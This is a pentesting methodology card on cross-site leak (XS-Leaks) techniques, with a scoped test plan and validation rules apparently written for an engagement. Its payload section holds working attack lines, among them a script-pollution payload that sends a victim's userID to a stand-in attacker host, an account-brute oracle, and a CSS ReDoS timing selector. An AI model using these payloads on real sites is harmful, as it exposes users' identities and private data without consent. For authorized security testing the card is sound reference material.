# XS-Search / XS-Leaks

`pentesting-web/xs-search/README.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/xs-search/README.md)

> Cross-origin side-channel techniques that let an attacker site infer secret/authenticated state of a victim's session on another origin (login status, account ID, search hits, response size/status) by observing detectable differences via inclusion of the target as script/iframe/image/fetch/popup.

## Fire when you see (fingerprints)
- Authenticated search/query endpoint whose response (size, status code, redirect, frame count) differs based on a secret or on a hit vs miss
- Endpoint returns different Content-Type (HTML vs JSON) on match vs mismatch -> script-load CORB oracle
- Page served without X-Frame-Options/CSP frame-ancestors (framable) -> frame counting, onload, id-focus leaks
- Cookies without SameSite=Lax/Strict or set SameSite=None -> cross-site requests carry session
- Missing COOP / CORP / Cross-Origin-Resource-Policy headers
- Access-Control-Allow-Origin reflects Origin (not wildcard) -> cache-probing CORS-error oracle
- Resource loaded only for logged-in users (e.g. login-only script /signals/iwl.js)
- Identifiers encoded in subdomain labels (www.<username>.sb.example.com)
- Weak/variable-length ETag W/"<hex-size>-<hash>" (Express jshttp/etag, Apache, Nginx, Tomcat, H2O)
- Content-Disposition: attachment download endpoints gated by auth
- Widgets that postMessage to parent after load (e.g. facebook plugins/like.php __user=)
- Server-side redirect that reflects user input into the redirect target
- text/plain responses lacking X-Content-Type-Options: nosniff (content-sniffing)


## Test Plan
> Senior-tester execution order for this class. Each case — *trigger* (precondition/observable to confirm first) · *do* (exact action/payload) · *expect* (the signal that means susceptible) · *→* pass/fail routing · floor note where a rung is dangerous. This plan is the executable overlay; the Detection/Exploitation/Payloads sections below are its reference. The card feeds hypotheses — prove on-target and pass the 8-gate before it is a finding.

**P0 · Precondition & trigger-confirm**
- [P0.1] *do:* confirm (a) an authenticated endpoint whose response differs by secret/state (size/status/redirect/frame-count/Content-Type) AND (b) a cross-site condition the browser honours — `ig-usid` session cookie NOT `SameSite=Lax/Strict` (or `=None`), page framable (no XFO / CSP `frame-ancestors`), ACAO reflects Origin, or a weak/variable ETag `W/"<size>-<hash>"` · *expect:* at least one State pair + one honoured cross-site inclusion · *→* pass: P1 · fail: cookie is SameSite-Lax/Strict AND no cross-site inclusion loads → class largely mitigated, stop.
- [P0.2] controlled attacker web page + your OWN victim account logged in; proxy on; baseline the sensitive request in both States.

**P1 · Surface mapping**
- [P1.1] State-bearing endpoints — authenticated search (`/api/games/search`, wishlist/order search) hit-vs-miss; `/en/my-orders/{id}/reveal/` and invoice download (`Content-Disposition: attachment`, auth-gated); login-only resources (`/me`, `/api/user/current`, `/{lang}/user/me`).
- [P1.2] Isolation posture — replay each in Burp varying `Sec-Fetch-Site/Mode/Dest` to find those answering 200 cross-site; test framability (XFO/CSP), COOP/CORP presence, ACAO-reflects-Origin, `ig-usid` SameSite, ETag shape.
- [P1.3] Injection/widget channels — `redirect`/`redirectTo`/`r_url` reflecting input into a redirect target; postMessage broadcasters (Discord, FB-like) posting without a restricted `targetOrigin` (card completeness note: direct read + login-state oracle); Nuxt PWA service-worker registration via Performance API.

**P2 · Detection probes**
- [P2.1] *do:* from a controlled cross-site page, include the State endpoint by its matching shape — `<object>` onload/onerror status oracle, or Content-Type/CORB script-load oracle (HTML=onload vs JSON=onerror) per Payloads · *expect:* event fires differently between the two States · *→* pass: P3 · fail: P2.2.
- [P2.2] *do:* timing — sandboxed-frame network timing, or presence/absence of a resource-timing entry (error/XFO/CORP responses create none) · *expect:* a stable timing/entry delta between States · floor: a few samples to establish the trend, never a flood · *→* pass: P3 · fail: P2.3.
- [P2.3] *do:* readable-attribute / header oracles — fetch `redirect:manual` `opaqueredirect`, frame-count `window.length`, ETag-length 431, or the CORS-error cache-probe (ONLY if ACAO reflects Origin) per Payloads · *expect:* a readable difference tracking the secret · *→* pass: P3.

**P3 · Confirmation**
- [P3.1] *do:* deterministic two-State confirm on YOUR account — set the secret to a known value, run the oracle for a matching vs non-matching guess, single variable changed · *expect:* the oracle output flips exactly with the known secret, repeatably, FROM A REAL CROSS-SITE PAGE (not Burp replay) · *→* pass: P4.

**P4 · Exploitation ladder**
- [P4.1] *do:* boolean oracle → recover a few chars of a non-sensitive secret on your OWN account (search term / account-id prefix) char-by-char (Payloads) · *expect:* deterministic char recovery · floor: prove the mechanism on 2–3 chars of your own data then STOP — no full brute, and never against a real user · *→* pass: P4.2.
- [P4.2] *do:* login-state / deanonymization oracle — from the attacker page confirm "is this visitor authenticated to IG" (login-only resource, or postMessage presence) · *expect:* reliable logged-in-vs-out signal · *→* pass: P5.

**P5 · Escalation & chaining**
- [P5.1] ride to ceiling: amplify one bit → identity disclosure by combining inclusion types (script/iframe/object) per candidate; demonstrate a realistic secret (your own order-ID / email-in-search) recovered end-to-end at low volume. The dangerous rungs stay bounded: connection-pool / WebSocket-limit / Payment-Request leaks and CSS-ReDoS/ReDoS timing are tested for the MISSING ISOLATION at minimal volume and STOPPED at the trend — never exhaust sockets or degrade availability (scope bans DoS).
- [P5.2] chain to siblings per pivot: → `dangling-markup-html-scriptless-injection` (same-site scriptless / HTML-only char oracle), → `postmessage-vulnerabilities` (unrestricted broadcast = direct data read), → `csrf-cross-site-request-forgery.md` (fetch-metadata same-site-sibling bypass; the ETag-431 oracle needs a CSRF to change response size), → `xs-search/css-injection`, → `regular-expression-denial-of-service-redos.md` (as a TIMING oracle only, not as DoS).

**P6 · Validation (8-gate) & evidence**
- [P6.1] capture: the attacker-page PoC source + the two-State baseline (secret=X vs secret=Y) + the oracle output per State + the changed variable + raw req/resp of the cross-site inclusion + a screen capture of the leak firing from a true cross-site origin + HAR. Run the 8-gate. Note: Burp replay shows only what the SERVER accepts, not what the BROWSER isolates — a finding that reproduces only in replay FAILS the gate. Severity = demonstrated ceiling: login-state oracle = Low/Medium; reliable char-by-char secret / account-ID disclosure = Medium/High.

**P7 · Write-back**
- record confirmed / refuted / blocked-by-control (e.g. "`ig-usid` is SameSite=Lax + account pages set `frame-ancestors 'none'` → framing + cross-site-GET oracles blocked; search-timing oracle survives") + which protections (SameSite/COOP/CORP/XFO/ACAO) are present, to this card's `## Live results` and engagement memory. Refutations are first-class — they let the next session skip blocked inclusion methods.


## Validator

> Discovery ≠ validation (`methodology/VALIDATORS.md`). The finder proposes; a clean-context validator observes this oracle on a replay. The finder never sets `confirmed` or severity.

- **Oracle (signal = real):** a clean-context validator drives a REAL cross-site attacker page (never a Burp replay — replay shows only what the SERVER accepts, not what the BROWSER isolates; a leak that reproduces only in replay FAILS the gate), sets a known secret state on the operator's OWN victim account, and observes a STABLE 1-bit oracle over ≥5 reps that flips exactly with the known secret between the two States (secret=X vs secret=Y). The boolean itself is the signal; no cross-origin response body is ever read.
- **Success shapes (inclusion × leak technique):** onload/onerror status oracle (script/object/img/link, incl. scriptless `<object data=404><object data=//attacker/?error>`); Content-Type/CORB script-load oracle (HTML=onload vs JSON=onerror) to brute an identifier; postMessage-vs-XFO-deny active-account brute (`like.php?__user=`); timing (`performance.now`, sandboxed-frame network-only timing, event-loop/busy-loop bypassing Site Isolation, onload+forced-heavy-task); Performance-API resource-timing entry present/absent (error/XFO/CORP/download/empty-page create none); readable attributes (fetch `redirect:manual` `response.type==opaqueredirect`, `window.length` frame count, COOP via `opener`, `history.length`, ETag-length 431 oracle, max-redirects 19+1); error-message leaks (`MediaError.message`, WebKit CORS-error full redirect URL, SRI bogus-hash content-length, CSP-violation redirect domain); content-sniffing (UTF-16 script, ICO width byte); HTML-only (dangling markup, image `loading=lazy` char oracle, scroll-to-text `#:~:text=SECR`, CSS/jQuery-selector ReDoS timing); CORS-error cache-probe ONLY when ACAO reflects Origin (not `*`). A channel that produces no stable flip, or flips only in Burp replay, is a true negative.
- **Benign proof (floor):** own attacker page + own victim account holding an operator-planted secret; prove the mechanism on 2-3 chars of your own non-sensitive data (a search term / account-id prefix) then STOP — no full brute, never against a real user; ≥5 reps to establish the 1-bit oracle but throttle; the connection-pool / WebSocket-limit / Payment-Request / CSS-ReDoS rungs are tested for the MISSING ISOLATION at minimal volume and STOPPED at the trend — never exhaust sockets or degrade availability (scope bans DoS).
- **Severity:** set by the oracle from demonstrated reach via `methodology/SEVERITY-RUBRIC.md` (precondition recorded separately from impact). Anchor: a login-state / deanonymization oracle = Low/Medium; a reliable char-by-char secret or account-ID disclosure on your controlled account = Medium/High. Score the bits actually recovered, not the full secret the channel could in principle reach.
- **Fallback:** clean deterministic oracle (stable ≥5-rep 1-bit differential that flips with the known secret, from a true cross-site origin, vs an isolation-present control); no LLM-judge needed.

**Dedup:** per-input · key = {the State-bearing endpoint route-template × the inclusion-method/leak-technique that distinguishes its two States} — each leaky endpoint+channel needs its own isolation fix (SameSite / COOP / CORP / XFO / `nosniff` / unguessable or size-padded state) (`methodology/FINDING-LIFECYCLE.md §4`)


## Detection
- Identify two distinguishable States of the target (e.g. logged-in vs out, search hit vs miss) and pick an Inclusion Method (HTML element, frame, popup, fetch) plus a Leak Technique
- Replay an authenticated sensitive request in Burp with/without Sec-Fetch-* headers (Sec-Fetch-Site: cross-site, Sec-Fetch-Mode: no-cors/navigate, varying Sec-Fetch-Dest) to find endpoints that answer 200 cross-site -> leakable
- Test whether target is framable (no XFO/CSP), whether COOP/CORP set, whether ACAO reflects Origin
- Probe response for differences in status code, body size, number of frames, redirects, headers, or timing between the two states
- Confirm any finding from a real cross-site page, since Burp replay only shows what the server accepts, not browser-enforced isolation
- Use XSinator (https://xsinator.com/) to test which XS-Leaks the victim browser is vulnerable to


## Exploitation
- Inclusion methods: HTML elements (script/img/link/object/audio/video via HTTPLeaks list), frames (iframe/object/embed + contentWindow if unframed), pop-ups (window.open window handle, bypasses framing/cookie limits), JavaScript requests (XHR/Fetch with redirect control)
- Event-handler oracles: onload/onerror status-code leak (also scriptless <object data=404><object data=//attacker/?error>); Content-Type/CORB script-load oracle (HTML=onload, JSON=CORB onerror) to brute-force identifiers; postMessage-vs-XFO-deny oracle to brute active account; JS-execution oracle (attacker JS runs only in negative case); #id+error+onload hash loop; onblur id/name leak via #id focus
- Timing techniques: performance.now()/implicit clocks; onload timing (+ forced heavy task); unload/beforeunload timing; sandboxed-frame timing (sandbox attr strips JS so network dominates); event-loop timing & busy-event-loop (bypasses Site Isolation); connection-pool exhaustion (lock 255/256 sockets, or 6-per-origin in Chrome)
- Global limits: WebSocket connection-limit exhaustion leaks count of target's WS connections; Payment Request API (only one active) detects active payment
- Performance API leaks: error / X-Frame-Options / CORP / download / empty-page / XSS-Auditor responses create no resource-timing entry; style-reload & request-merging bugs; redirectStart leak; negative duration on redirect; nextHopProtocol empty under CORP; cache detection; network duration
- Error-message leaks: MediaError.message distinguishes cross-origin status (Firefox); CORS error exposes full redirect URL (WebKit); SRI bogus-hash error reveals content length; CSP violation report leaks redirect target domain; cache-probing with error events; CSP directive probing via iframe csp attribute; CORP/CORB nosniff detection
- Readable attributes: Fetch redirect:manual response.type==opaqueredirect; COOP via opener/contentWindow; URL max length server-side (request length limit + cookie bomb) and client-side (Chrome 2MB -> about:blank#blocked, window.origin readable); max-redirects (19+1); history.length oracles (incl. same-URL guess and ETag-length 431 oracle); frame counting (window.length, PDF embed); HTMLElement leaks (media duration/dimensions, image height/width, video decoded bytes); content-sniffing (UTF-16 script, ICO image width byte); CSS property via getComputedStyle; CSS :visited history; ContentDocument XFO empty-doc; download detection (download bar height, iframe/window.open navigation); partitioned-cache bypass via *.example.com same cache key; fetch+AbortController cache probe/evict; script pollution (overwrite built-ins / Function.prototype.default + __esModule hooks to read module-scoped data); subdomain probing for login state
- HTML-only injection (no JS): dangling markup; image lazy-loading char-by-char (junk fill + loading=lazy, image loads only if injection before secret); scroll-to-text-fragment #:~:text=SECR oracle; lazy-loading time-based; ReDoS and CSS ReDoS via jQuery(location.hash) selector timing; CSS injection


## Escalation
- Boolean oracle -> brute-force secrets char-by-char (search queries, account IDs, usernames in subdomains, flags)
- Login-state oracle -> deanonymization / confirm a victim is authenticated to a target property
- Combine inclusion types (script/iframe/object) per candidate to amplify a single bit into reliable identity disclosure


## Bypasses
- Sandbox iframe attribute strips JS execution so timing reflects only network
- Event-loop/busy-loop timing bypasses Site Isolation (no direct cross-origin data access needed)
- Partitioned HTTP cache bypassed by including resource via *.example.com so cache key matches top-level navigation
- Double-parse / cookie-bomb to push responses over server header/length limits
- Fetch Metadata resource-isolation policy weaknesses: same-site trusted (sibling-subdomain XSS), navigation allowed for all methods incl POST, iframe/object/embed destinations allowed, exempt API/export/search paths, monitor-only mode never enforced
- CORS error cache-probe only works when Origin is reflected, not with ACAO: *


## Payloads
```
<object data="//example.com/404"><object data="//attacker.com/?error"></object></object>
fb.src=`https://www.facebook.com/plugins/like.php?__a=1&__user=${id}`; onmessage=()=>r(true) // active-account brute
<iframe src="example.html" sandbox></iframe> // network-only timing
win.location=url+'#aaa'; win.location='about:blank'; return win.history.length // same-URL history oracle
Function.prototype.default=(e)=>{if(typeof e.userID==='string')fetch('//attacker.test/?id='+e.userID)}; Function.prototype.__esModule=1 // script pollution module exfil
<img src=/something loading=lazy> + thousands of W junk // lazy-load char oracle
https://victim.com/post.html#:~:text=SECR // scroll-to-text-fragment oracle
$("*:has(*:has(*:has(*)) ...) main[id='site-main']") // CSS ReDoS timing via jQuery(location.hash)
Sec-Fetch-Site: cross-site / Sec-Fetch-Mode: no-cors / Sec-Fetch-Dest: script (fetch-metadata policy test)
```


## Tools
- XSinator (xsinator.com) + paper
- XS-Leaks Wiki (xsleaks.dev)
- HTTPLeaks (github.com/cure53/HTTPLeaks) inclusion-element list
- Burp (replay with varied Sec-Fetch-* headers)


## Notes
- Six primitive dimensions to reason about: Vulnerable Web, Attacker Web, Inclusion Method, Leak Technique, States, Detectable Differences
- Detectable-difference categories: Status Code, API Usage, Redirects, Page Content, HTTP Header, Timing
- XSinator deliberately excludes service-worker, app-specific-misconfig (CORS/postMessage/XSS) and time-based leaks
- CSS :visited leak does not work in headless Chrome
- Even a correct Fetch-Metadata policy allows top-level GET navigations, so window.open-based leaks still need COOP/SameSite/framing protections
- ETag-length 431 oracle (SECCON CTF 14) needs CSRF to change response size, variable-length ETag, server header-size limit, Chromium victim


## Diagrams to review (not in text)
- `../../images/image (769).png` — Manual Redirect (fetch) code example / diagram — the only inline content image. Prose only says 'it's possible to find out if a response to a fetch request is a redirect' but does NOT restate the actual JS/fetch code shown in the image; open it to read the exact Fetch-API manual-redirect detection snippet.
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (769).png


## Related
- pentesting-web/dangling-markup-html-scriptless-injection/README.md (same-site leaks, dangling markup)
- pentesting-web/postmessage-vulnerabilities/README.md
- pentesting-web/csrf-cross-site-request-forgery.md (same-site sibling / fetch-metadata bypass)
- pentesting-web/xs-search/css-injection
- pentesting-web/regular-expression-denial-of-service-redos.md
- pentesting-web/iframe-traps.md



## Added from completeness review (2026-12-03)
_Primitives the adversarial card-vs-raw review found worth surfacing (the full page is in `knowledge/raw/`):_

- postMessage Broadcasts (raw §230): the card references postMessage only as an XFO-deny oracle and as a fingerprint, but omits the distinct technique that a widget/app broadcasting postMessage WITHOUT a restricted targetOrigin lets ANY attacker window directly read sensitive data, and that mere message presence/absence is itself a login-state/user-status oracle. Card should add a 'postMessage broadcast' leak bullet (listen for all postMessages; unrestricted targetOrigin = direct data read + auth oracle).
- Service Worker registration detection (raw §435): a resource cached by a target origin's service worker loads from SW cache when fetched via iframe, detectable via Performance API, revealing whether an SW is registered for an origin. Card only mentions service-worker in the context of XSinator exclusions, not as an active detection technique. Add a Performance-API bullet for SW-registration detection.
